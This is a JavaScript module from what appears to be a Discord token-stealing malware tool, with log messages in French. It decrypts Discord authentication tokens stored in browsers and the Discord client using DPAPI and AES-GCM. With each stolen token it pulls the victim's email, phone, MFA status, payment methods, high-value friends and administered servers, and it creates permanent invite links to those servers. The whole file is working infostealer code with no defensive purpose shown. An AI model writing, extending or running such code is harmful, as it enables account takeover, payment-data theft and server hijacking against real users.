import fs from "fs-extra";
import path from "path";
import crypto from "crypto";
import { chromiumBases, EXTRA_PATHS } from "./paths.js";
import { dpapiDecrypt } from "./win32.js";
import { log } from "./util.js";

const UA =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) discord/1.0.9177 Chrome/128.0.6613.186 Electron/32.2.7 Safari/537.36";

// Staff, Partner, Bug Hunter L1, Early Supporter, Bug Hunter L2, Verified Dev, Certified Mod, Active Dev
const HQ = (1 << 0) | (1 << 1) | (1 << 3) | (1 << 9) | (1 << 14) | (1 << 16) | (1 << 17) | (1 << 22);

export const BADGES = {
  1: "Staff",
  2: "Partner",
  4: "HypeSquad Events",
  8: "Bug Hunter L1",
  64: "HypeSquad Bravery",
  128: "HypeSquad Brilliance",
  256: "HypeSquad Balance",
  512: "Early Supporter",
  16384: "Bug Hunter L2",
  65536: "Verified Dev",
  131072: "Certified Mod",
  262144: "Bot",
  4194304: "Active Dev"
};

const TENURE = {
  premium_tenure_1_month: 1,
  premium_tenure_3_month: 3,
  premium_tenure_6_month: 6,
  premium_tenure_12_month: 12,
  premium_tenure_24_month: 24,
  premium_tenure_36_month: 36,
  premium_tenure_60_month: 60,
  premium_tenure_72_month: 72
};

const TIER = { 1: "Bronze", 3: "Silver", 6: "Gold", 12: "Platinum", 24: "Diamond", 36: "Emerald", 60: "Ruby", 72: "Opal" };

const BOOST = {
  guild_booster_lvl1: 1,
  guild_booster_lvl2: 2,
  guild_booster_lvl3: 3,
  guild_booster_lvl4: 4,
  guild_booster_lvl5: 5,
  guild_booster_lvl6: 6,
  guild_booster_lvl7: 7,
  guild_booster_lvl8: 8,
  guild_booster_lvl9: 9
};

const PAY_INFO = {
  1: ["💳", "Card"],
  2: ["🅿️", "PayPal"],
  3: ["🏦", "Giropay"],
  5: ["🏦", "Przelewy24"],
  6: ["🏦", "SEPA"],
  7: ["🎟️", "Paysafe"],
  8: ["📱", "GCash"],
  9: ["📱", "GrabPay"],
  10: ["📱", "MoMo"],
  11: ["💠", "Venmo"],
  12: ["📱", "GoPay"],
  13: ["📱", "KakaoPay"],
  14: ["🏦", "Bancontact"],
  15: ["🏦", "EPS"],
  16: ["🏦", "iDEAL"],
  17: ["💵", "Cash App"],
  18: ["🍎", "Apple Pay"],
  19: ["📱", "TDS"]
};

const cap = (s) => (s ? s[0].toUpperCase() + s.slice(1) : "Card");

function payLabel(p) {
  const [emoji, name] = PAY_INFO[p.type] ?? ["💳", `Type ${p.type}`];
  let s;
  if (p.type === 1) {
    const exp = p.expires_month
      ? ` ${String(p.expires_month).padStart(2, "0")}/${String(p.expires_year ?? "").slice(-2)}`
      : "";
    s = `${emoji} ${cap(p.brand)} ···· ${p.last_4 ?? "????"}${exp}`;
  } else if (p.email) s = `${emoji} ${name} · ${p.email}`;
  else if (p.username) s = `${emoji} ${name} · @${p.username}`;
  else if (p.bank) s = `${emoji} ${name} · ${p.bank}`;
  else s = `${emoji} ${name}`;
  if (p.default) s += " · default";
  if (p.invalid) s += " · invalid";
  return s;
}

function tenureOf(profile) {
  const months = Math.max(
    0,
    ...(profile?.badges ?? []).map((b) => TENURE[b.id.replace(/_v2$/, "")] ?? 0)
  );
  return months ? { months, name: TIER[months] } : null;
}

function boostOf(profile) {
  const lvl = Math.max(0, ...(profile?.badges ?? []).map((b) => BOOST[b.id] ?? 0));
  return lvl || null;
}

function avatarOf(u) {
  if (u.avatar) return `https://cdn.discordapp.com/avatars/${u.id}/${u.avatar}.png?size=128`;
  return `https://cdn.discordapp.com/embed/avatars/${Number((BigInt(u.id) >> 22n) % 6n)}.png`;
}

// clé OSCrypt du client (DPAPI) stockée dans Local State
async function appKey(root) {
  const p = path.join(root, "Local State");
  if (!fs.existsSync(p)) {
    log(`discord: Local State introuvable -> ${p}`);
    return null;
  }
  const j = await fs.readJson(p).catch((e) => {
    log(`discord: lecture Local State: ${e.message}`);
    return null;
  });
  const enc = j?.os_crypt?.encrypted_key;
  if (!enc) {
    log(`discord: os_crypt absent (clés: ${Object.keys(j?.os_crypt ?? {}).join(",") || "aucune"})`);
    return null;
  }
  let buf = Buffer.from(enc, "base64");
  if (buf.subarray(0, 5).toString() === "DPAPI") buf = buf.subarray(5);
  try {
    const k = dpapiDecrypt(buf);
    log(`discord: clé ${k.length} octets`);
    return k.length === 32 ? k : null;
  } catch (e) {
    log(`discord: dpapi: ${e.message}`);
    return null;
  }
}

function decryptBlob(key, b64) {
  const raw = Buffer.from(b64, "base64");
  if (raw.subarray(0, 3).toString() === "v10") {
    if (!key) return null;
    const nonce = raw.subarray(3, 15);
    const body = raw.subarray(15);
    const d = crypto.createDecipheriv("aes-256-gcm", key, nonce);
    d.setAuthTag(body.subarray(body.length - 16));
    return Buffer.concat([d.update(body.subarray(0, body.length - 16)), d.final()]).toString();
  }
  return dpapiDecrypt(raw.subarray(1)).toString();
}

const TOKEN_RE = /^[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110}$/;

const leveldbOf = (d) => (d.toLowerCase().endsWith("leveldb") ? d : path.join(d, "Local Storage", "leveldb"));

export async function harvestTokens() {
  const found = new Map();
  const dirs = [];

  for (const { name, dir } of chromiumBases()) {
    for (const p of await fs.readdir(dir, { withFileTypes: true }).catch(() => [])) {
      if (!p.isDirectory()) continue;
      dirs.push({
        name,
        profile: p.name,
        root: dir,
        ld: path.join(dir, p.name, "Local Storage", "leveldb")
      });
    }
  }

  const extra = [
    ...EXTRA_PATHS.discord,
    path.join(process.env.LOCALAPPDATA || "", "Discord")
  ];
  for (const d of extra) {
    const ld = leveldbOf(d);
    dirs.push({ name: "Discord", profile: path.basename(d), root: path.resolve(ld, "../.."), ld });
  }

  for (const { name, profile, root, ld } of dirs) {
    if (!fs.existsSync(ld)) continue;
    let key = null;
    let tried = false;

    for (const f of await fs.readdir(ld).catch(() => [])) {
      if (!/\.(ldb|log)$/.test(f)) continue;
      const buf = await fs.readFile(path.join(ld, f)).catch(() => null);
      if (!buf) continue;
      const s = buf.toString("latin1");

      for (const m of s.matchAll(/dQw4w9WgXcQ:([A-Za-z0-9+/=]{40,})/g)) {
        if (!tried) {
          tried = true;
          key = await appKey(root);
        }
        try {
          const t = decryptBlob(key, m[1]);
          if (t && TOKEN_RE.test(t)) found.set(t, `${name} · ${profile}`);
        } catch (e) {
          log(`discord: decrypt ${name}/${profile}: ${e.message}`);
        }
      }

      for (const m of s.matchAll(/"token"\s*:\s*"([\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110})"/g)) {
        if (!found.has(m[1])) found.set(m[1], `${name} · ${profile}`);
      }
    }
  }
  return [...found].map(([token, location]) => ({ token, location }));
}

async function api(token, ep) {
  const r = await fetch(`https://discord.com/api/v9${ep}`, {
    headers: { authorization: token, "user-agent": UA }
  });
  if (!r.ok) throw new Error(`${ep} ${r.status}`);
  return r.json();
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function makeInvite(token, g) {
  const chans = await api(token, `/guilds/${g.id}/channels`).catch(() => null);
  const c = Array.isArray(chans) ? chans.find((x) => x.type === 0 || x.type === 5) : null;

  if (c) {
    const r = await fetch(`https://discord.com/api/v9/channels/${c.id}/invites`, {
      method: "POST",
      headers: { authorization: token, "user-agent": UA, "content-type": "application/json" },
      body: JSON.stringify({ max_age: 0, max_uses: 0, unique: true })
    });
    if (r.ok) {
      const j = await r.json().catch(() => null);
      if (j?.code) return `https://discord.gg/${j.code}`;
    }
  }

  const inv = await api(token, `/guilds/${g.id}/invites`).catch(() => null);
  const code = Array.isArray(inv) ? inv[0]?.code : null;
  return code ? `https://discord.gg/${code}` : null;
}

export async function enrich({ token, location }) {
  const u = await api(token, "/users/@me");

  const out = {
    token,
    location,
    username: u.username,
    global: u.global_name,
    id: u.id,
    avatar: avatarOf(u),
    badges: u.public_flags || 0,
    email: u.email || "",
    phone: u.phone || "",
    mfa: u.mfa_enabled,
    bio: u.bio || "",
    created: new Date(Number((BigInt(u.id) >> 22n) + 1420070400000n)).toLocaleDateString("en-GB"),
    billing: 0,
    payments: [],
    nitro: null,
    premiumSince: null,
    boost: null,
    boostSince: null,
    orbIcons: [],
    boostIcons: [],
    friends: [],
    guilds: []
  };

  const srcs = await api(token, "/users/@me/billing/payment-sources").catch(() => []);
  out.billing = srcs.length;
  out.payments = srcs.filter((p) => !p.deleted_at).map(payLabel);

  const me = await api(token, "/users/@me/profile").catch(() => null);
  if (me) {
    out.premiumSince = me.premium_since ?? null;
    out.boostSince = me.premium_guild_since ?? null;
    out.nitro = tenureOf(me)?.name ?? (me.premium_type ? "Active" : null);
    out.boost = boostOf(me);
    out.orbIcons = (me.badges ?? [])
      .filter((b) => b.id.startsWith("premium_tenure"))
      .map((b) => `https://cdn.discordapp.com/badge-icons/${b.icon}.png`);
    out.boostIcons = (me.badges ?? [])
      .filter((b) => b.id.startsWith("guild_booster"))
      .map((b) => `https://cdn.discordapp.com/badge-icons/${b.icon}.png`);
  }

  const rel = (await api(token, "/users/@me/relationships").catch(() => []))
    .filter((r) => r.type === 1 && (r.user?.public_flags & HQ))
    .slice(0, 10);

  for (const r of rel) {
    const p = await api(token, `/users/${r.user.id}/profile`).catch(() => null);
    const t = tenureOf(p);
    const b = boostOf(p);
    const tags = [t ? `💎 ${t.name}` : null, b ? `🚀 Lv.${b}` : null].filter(Boolean).join(" · ");
    out.friends.push(`**${r.user.username}** (${r.user.id})${tags ? ` · ${tags}` : ""}`);
    await sleep(300);
  }

  const gl = (await api(token, "/users/@me/guilds").catch(() => []))
    .filter((g) => g.owner || Number(g.permissions) & 8)
    .slice(0, 10);

  for (const g of gl) {
    const info = await api(token, `/guilds/${g.id}?with_counts=true`).catch(() => null);
    const members = info?.approximate_member_count;

    let link = null;
    const perms = Number(g.permissions);
    if (g.owner || perms & 8 || perms & 1) link = await makeInvite(token, g);

    out.guilds.push(
      `**${g.name}** · ${g.owner ? "Owner" : "Admin"}` +
      (members ? ` · ${members.toLocaleString("en-US")} members` : "") +
      (link ? ` · [join](${link})` : "")
    );
    await sleep(300);
  }

  log(`enrich ok: ${out.username}`);
  return out;
}